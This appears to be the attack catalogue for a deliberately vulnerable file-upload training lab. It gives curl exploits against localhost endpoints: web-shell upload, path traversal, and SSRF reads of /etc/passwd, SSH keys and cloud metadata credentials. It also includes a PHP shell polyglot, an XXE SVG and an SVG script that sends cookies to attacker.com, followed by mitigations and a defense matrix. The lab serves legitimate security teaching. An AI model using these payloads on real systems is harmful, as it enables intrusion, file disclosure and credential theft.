# All Possible Attacks - File Upload Vulnerability Lab

## Overview

This document comprehensively lists all possible attack vectors that can be applied to file upload functionality, both those implemented in this lab and additional real-world scenarios.

---

## ✅ Attacks Implemented in This Lab

### 1. **Arbitrary File Upload (Unrestricted)**
**CWE-434** | **OWASP A03:2021**

**Description:**  
Upload executable files (PHP, Python, JSP, ASP, etc.) that can be executed by the web server.

**Implementation in Lab:**
- Vulnerable endpoint accepts any file type
- No extension whitelist
- Content-Type easily spoofed

**Exploitation:**
```bash
# Upload PHP web shell
curl -X POST http://localhost:8000/api/upload/vulnerable \
  -F "file=@shell.php" \
  -F "username=attacker"

# Access shell
curl http://localhost:8000/uploads/shell.php?cmd=whoami
```

**Impact:** Remote Code Execution (RCE), full server compromise

---

### 2. **Path Traversal / Directory Traversal**
**CWE-22** | **OWASP A01:2021**

**Description:**  
Use `../` sequences in filename to write files outside intended directory.

**Implementation in Lab:**
- Original filename used without sanitization
- No path normalization

**Exploitation:**
```bash
# Write to /tmp
curl -X POST http://localhost:8000/api/upload/vulnerable \
  -F "file=@malicious.txt;filename=../../../tmp/backdoor.txt" \
  -F "username=attacker"

# Overwrite application files
curl -X POST http://localhost:8000/api/upload/vulnerable \
  -F "file=@evil.py;filename=../../upload_app/views.py" \
  -F "username=attacker"
```

**Impact:** Arbitrary file write, configuration tampering, persistence

---

### 3. **Server-Side Request Forgery (SSRF) - File Protocol**
**CWE-918** | **OWASP A10:2021**

**Description:**  
Use `file://` protocol to read local files from server filesystem.

**Implementation in Lab:**
- URL import feature with no protocol validation
- Direct access to filesystem

**Exploitation:**
```bash
# Read flag file
curl -X POST http://localhost:8000/api/import/vulnerable \
  -H "Content-Type: application/json" \
  -d '{"url": "file:///home/jeid/Desktop/projects/websec/data/secret.flag", "username": "attacker"}'

# Read /etc/passwd
curl -X POST http://localhost:8000/api/import/vulnerable \
  -H "Content-Type: application/json" \
  -d '{"url": "file:///etc/passwd", "username": "attacker"}'

# Read SSH keys
curl -X POST http://localhost:8000/api/import/vulnerable \
  -H "Content-Type: application/json" \
  -d '{"url": "file:///home/user/.ssh/id_rsa", "username": "attacker"}'
```

**Impact:** Sensitive file disclosure, credentials theft, flag capture

---

### 4. **SSRF - Internal Network Access**
**CWE-918**

**Description:**  
Access internal network services not exposed to internet.

**Implementation in Lab:**
- No IP address validation
- Private IPs (127.0.0.1, 192.168.x.x) accessible

**Exploitation:**
```bash
# Access localhost services
curl -X POST http://localhost:8000/api/import/vulnerable \
  -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:8000/api/debug", "username": "attacker"}'

# Access internal Redis
curl -X POST http://localhost:8000/api/import/vulnerable \
  -H "Content-Type: application/json" \
  -d '{"url": "http://localhost:6379/", "username": "attacker"}'

# Internal API
curl -X POST http://localhost:8000/api/import/vulnerable \
  -H "Content-Type: application/json" \
  -d '{"url": "http://192.168.1.10/admin", "username": "attacker"}'
```

**Impact:** Internal network enumeration, service exploitation, data theft

---

### 5. **Information Disclosure**
**CWE-200** | **OWASP A01:2021**

**Description:**  
Debug endpoints reveal system paths and configuration.

**Implementation in Lab:**
- `/api/debug` endpoint exposes sensitive information
- No authentication required

**Exploitation:**
```bash
curl http://localhost:8000/api/debug
```

**Response:**
```json
{
  "base_dir": "/home/jeid/Desktop/projects/websec",
  "media_root": "/home/jeid/Desktop/projects/websec/uploads",
  "flag_file": "/home/jeid/Desktop/projects/websec/data/secret.flag",
  "debug": true
}
```

**Impact:** Assists targeted attacks, reveals sensitive paths

---

### 6. **Content-Type Spoofing**
**CWE-646**

**Description:**  
Bypass validation by manipulating HTTP Content-Type header.

**Implementation in Lab:**
- Only checks Content-Type header
- No magic byte validation

**Exploitation:**
```bash
# Upload .php with fake image Content-Type
curl -X POST http://localhost:8000/api/upload/vulnerable \
  -F "file=@shell.php;type=image/jpeg" \
  -F "username=attacker"
```

**Impact:** Bypass weak filters, upload malicious files

---

### 7. **No File Size Limits (Storage Exhaustion)**
**CWE-770** | **Denial of Service**

**Description:**  
Upload extremely large files to exhaust disk space.

**Implementation in Lab:**
- No maximum file size enforced

**Exploitation:**
```bash
# Create 10GB file
dd if=/dev/zero of=huge.jpg bs=1G count=10

# Upload
curl -X POST http://localhost:8000/api/upload/vulnerable \
  -F "file=@huge.jpg" \
  -F "username=attacker"
```

**Impact:** Service disruption, DoS, increased costs

---

### 8. **Files Stored in Webroot**
**CWE-552**

**Description:**  
Uploaded files directly accessible via HTTP.

**Implementation in Lab:**
- Files saved to `/uploads/` (web-accessible)
- Django serves files directly

**Exploitation:**
```bash
# Direct access to uploaded shell
curl http://localhost:8000/uploads/shell.php?cmd=id
```

**Impact:** Code execution, unrestricted access to uploads

---

## ⚠️ Additional Real-World Attacks (Not Implemented)

### 9. **Polyglot Files**
**Description:**  
Files valid as multiple formats (e.g., JPEG + PHP).

**Example:**
```bash
# Create polyglot
echo '<?php system($_GET["cmd"]); ?>' > poly.php
cat image.jpg >> poly.php
mv poly.php shell.jpg

# Upload as .jpg, execute as .php
```

**Mitigation:** Re-encode images, strict content validation

---

### 10. **XXE (XML External Entity) via SVG**
**CWE-611** | **OWASP A05:2021**

**Description:**  
SVG files with malicious XML entities to read local files.

**Example:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text x="0" y="20">&xxe;</text>
</svg>
```

**Impact:** Local file disclosure, SSRF

**Mitigation:** Disable XML entity processing, sanitize SVG

---

### 11. **Stored XSS via SVG**
**CWE-79** | **OWASP A03:2021**

**Description:**  
Upload SVG with embedded JavaScript.

**Example:**
```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <script>
    fetch('https://attacker.com/steal?cookie=' + document.cookie);
  </script>
</svg>
```

**Impact:** Session hijacking, account takeover

**Mitigation:** Sanitize SVG, set `Content-Type: image/svg+xml` with `nosniff`

---

### 12. **EXIF Data Exploitation**
**CWE-200**

**Description:**  
Images contain GPS coordinates, camera info, creator names.

**Example:**
```bash
# Extract EXIF
exiftool image.jpg
```

**Impact:** Privacy violations, metadata leakage

**Mitigation:** Strip EXIF on upload (implemented in fixed version)

---

### 13. **Image Bombs / Decompression Bombs**
**CWE-400** | **Denial of Service**

**Description:**  
Highly compressed images that expand to huge size.

**Example:**
- 42KB PNG expands to 42GB when loaded
- Crafted ZIP files (zip bombs)

**Impact:** Memory exhaustion, server crash

**Mitigation:** Dimension limits, memory limits during processing

---

### 14. **Double Extension Bypass**
**Description:**  
Use double extensions to bypass weak filters.

**Example:**
```bash
# Upload shell.php.jpg
# If server only checks last extension, accepts
# If server misconfigured, executes as PHP
```

**Mitigation:** Check all extensions, whitelist only

---

### 15. **Null Byte Injection**
**CWE-158** | **Legacy Attack**

**Description:**  
Use null byte (`%00`) to truncate filename.

**Example:**
```bash
# Upload shell.php%00.jpg
# Server sees: shell.php (null byte truncates .jpg)
```

**Impact:** Bypass extension filters

**Mitigation:** Use modern languages (Python 3, Go handle this), validate after decode

---

### 16. **MIME Type Confusion**
**Description:**  
Mismatch between extension and actual content.

**Example:**
```bash
# Upload .jpg that's actually .exe
# Browser executes based on content
```

**Mitigation:** Magic byte validation (implemented)

---

### 17. **Filename Overwrite / Race Condition**
**Description:**  
Upload same filename repeatedly to overwrite others' files.

**Example:**
```bash
# User A uploads profile.jpg
# Attacker uploads profile.jpg (overwrites A's)
```

**Impact:** Data loss, access to other users' files

**Mitigation:** Randomized filenames (implemented)

---

### 18. **Metadata Injection**
**Description:**  
Inject malicious metadata in image files.

**Example:**
```bash
# IPTC/XMP metadata with XSS payloads
exiftool -Comment='<script>alert(1)</script>' image.jpg
```

**Impact:** XSS when metadata displayed

**Mitigation:** Strip all metadata, sanitize display

---

### 19. **Image Rendering Vulnerabilities**
**Description:**  
Exploit bugs in image processing libraries (ImageMagick, GD).

**Example:**
- ImageTragick (CVE-2016-3714)
- Crafted images cause RCE

**Impact:** Remote code execution

**Mitigation:** Keep libraries updated, sandboxed processing

---

### 20. **Symbolic Link Attack**
**Description:**  
Upload symbolic link to sensitive file.

**Example:**
```bash
ln -s /etc/passwd evil.jpg
# If server follows symlinks, exposes /etc/passwd
```

**Impact:** File disclosure

**Mitigation:** Check for symlinks, disable symlink following

---

### 21. **Unicode/UTF-8 Bypass**
**Description:**  
Use Unicode characters to bypass filters.

**Example:**
```bash
# shell.php → shell.phρ (Greek rho instead of p)
# Visual identical, bypasses string matching
```

**Mitigation:** Normalize Unicode, strict validation

---

### 22. **Archive Extraction Vulnerabilities**
**Description:**  
If server auto-extracts archives (ZIP, TAR), exploit path traversal.

**Example:**
```bash
# ZIP containing ../../../etc/cron.d/backdoor
# Extracted outside intended directory
```

**Impact:** Arbitrary file write

**Mitigation:** Validate archive contents before extraction

---

### 23. **SSRF via Redirects**
**Description:**  
URL redirects to internal network.

**Example:**
```bash
# Upload from https://attacker.com/redirect
# Server follows to http://localhost:6379
```

**Mitigation:** Disable redirects, validate final URL

---

### 24. **DNS Rebinding**
**Description:**  
Attacker controls DNS to bypass IP checks.

**Example:**
```bash
# attacker.com initially resolves to 1.2.3.4 (passes check)
# Quickly changes to 127.0.0.1
# Server makes request to localhost
```

**Mitigation:** Re-check IP after DNS resolution, use connection pinning

---

### 25. **Time-of-Check to Time-of-Use (TOCTOU)**
**CWE-367**

**Description:**  
File validated as image, then replaced before saving.

**Example:**
```bash
# Thread 1: Validates image.jpg
# Thread 2: Replaces with shell.php before save
```

**Impact:** Validation bypass

**Mitigation:** Atomic operations, validate after save

---

### 26. **Cloud Metadata SSRF**
**Description:**  
Access cloud provider metadata endpoints.

**Example:**
```bash
# AWS
curl -X POST http://localhost:8000/api/import/vulnerable \
  -d '{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'

# Azure
curl ... -d '{"url": "http://169.254.169.254/metadata/instance?api-version=2021-02-01"}'

# GCP
curl ... -d '{"url": "http://metadata.google.internal/computeMetadata/v1/"}'
```

**Impact:** Cloud credentials theft, privilege escalation

**Mitigation:** Block 169.254.169.254, use IMDSv2

---

### 27. **Server-Side Template Injection via Filename**
**CWE-1336**

**Description:**  
If filename used in template, inject template syntax.

**Example:**
```bash
# Filename: {{7*7}}.jpg
# If rendered in template: 49.jpg
```

**Impact:** RCE through template engine

**Mitigation:** Sanitize filenames, escape template output

---

### 28. **HTTP Header Injection**
**Description:**  
Inject headers via filename in Content-Disposition.

**Example:**
```bash
# Filename: test.jpg\r\nX-Evil: injected
```

**Impact:** Header manipulation, response splitting

**Mitigation:** Sanitize filenames, proper HTTP encoding

---

### 29. **GraphQL Upload Vulnerabilities**
**Description:**  
Specific to GraphQL file upload mutations.

**Example:**
```graphql
mutation {
  uploadFile(file: "malicious") {
    url
  }
}
```

**Impact:** Depends on implementation

**Mitigation:** Same as REST APIs

---

### 30. **Insecure Direct Object Reference (IDOR) on Files**
**CWE-639** | **OWASP A01:2021**

**Description:**  
Predictable file IDs allow access to others' files.

**Example:**
```bash
# Upload returns: /files/12345
# Attacker tries: /files/12344, /files/12343...
```

**Impact:** Unauthorized file access

**Mitigation:** UUIDs (implemented), access control

---

## 🛡️ Defense Matrix

| Attack | Implemented Fix | Status |
|--------|----------------|--------|
| Arbitrary File Upload | Extension whitelist | ✅ Fixed |
| Path Traversal | Filename randomization | ✅ Fixed |
| SSRF (file://) | Protocol validation | ✅ Fixed |
| SSRF (internal IPs) | IP blacklist | ✅ Fixed |
| Content-Type Spoofing | Magic byte validation | ✅ Fixed |
| No Size Limits | 5MB maximum | ✅ Fixed |
| Files in Webroot | Outside webroot storage | ✅ Fixed |
| Magic Byte Missing | Implemented validation | ✅ Fixed |
| Polyglot Files | Image re-encoding | ✅ Fixed |
| EXIF Exploitation | Strip EXIF | ✅ Fixed |
| Image Bombs | Dimension limits | ✅ Fixed |
| XSS via SVG | No SVG allowed | ✅ Fixed |
| XXE via SVG | No SVG allowed | ✅ Fixed |
| Metadata Injection | Re-encoding strips all | ✅ Fixed |
| Filename Overwrite | UUID filenames | ✅ Fixed |
| IDOR | UUID + path validation | ✅ Fixed |
| Double Extension | Whitelist enforcement | ✅ Fixed |
| SSRF Redirects | Not implemented | ⚠️ TODO |
| DNS Rebinding | Not implemented | ⚠️ TODO |
| TOCTOU | Atomic operations | ℹ️ Partial |
| Cloud Metadata SSRF | IP blacklist covers | ✅ Fixed |

---

## 📊 Attack Severity Classification

### Critical (CVSS 9.0-10.0)
- Remote Code Execution (RCE)
- SSRF to internal network with RCE
- Authentication bypass leading to RCE

### High (CVSS 7.0-8.9)
- SSRF (file read, internal network access)
- Path traversal (arbitrary write)
- Stored XSS
- XXE with file disclosure

### Medium (CVSS 4.0-6.9)
- Information disclosure
- Denial of Service (storage exhaustion)
- Metadata leakage
- File overwrite

### Low (CVSS 0.1-3.9)
- Minor information disclosure
- Rate limit bypass
- Cosmetic issues

---

## 🎯 Attack Scenarios by Attacker Profile

### Script Kiddie (Low Skill)
- Use automated tools (Burp Suite, OWASP ZAP)
- Upload known web shells
- Try common SSRF payloads
- **Success Rate:** Medium (depends on defenses)

### Penetration Tester (Medium Skill)
- Chain multiple vulnerabilities
- Bypass weak filters creatively
- Custom exploit development
- **Success Rate:** High

### APT (Advanced Persistent Threat)
- Zero-day exploits in image libraries
- Time-delayed attacks
- Cryptographic attacks on randomization
- **Success Rate:** Very High (with resources)

---

## 🔍 Detection & Monitoring

**Log These Events:**
```python
logger.warning('Upload blocked', extra={
    'ip': request.META['REMOTE_ADDR'],
    'reason': 'invalid_extension',
    'filename': original_filename,
    'size': file.size,
})
```

**Alerts:**
- Multiple upload failures from same IP
- Uploads with suspicious filenames (../, %00, etc.)
- Large file uploads
- SSRF attempts (file://, localhost URLs)
- Repeated validation failures

---

## 📚 References

- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [CWE-434: Unrestricted Upload](https://cwe.mitre.org/data/definitions/434.html)
- [CWE-918: SSRF](https://cwe.mitre.org/data/definitions/918.html)
- [PortSwigger: File Upload Vulnerabilities](https://portswigger.net/web-security/file-upload)
- [HackerOne Reports](https://hackerone.com/reports?query=file%20upload)

---

**Document Version:** 1.0  
**Last Updated:** November 16, 2025  
**Completeness:** 30+ attack vectors documented  
**Lab Coverage:** 8 primary attacks implemented & fixed
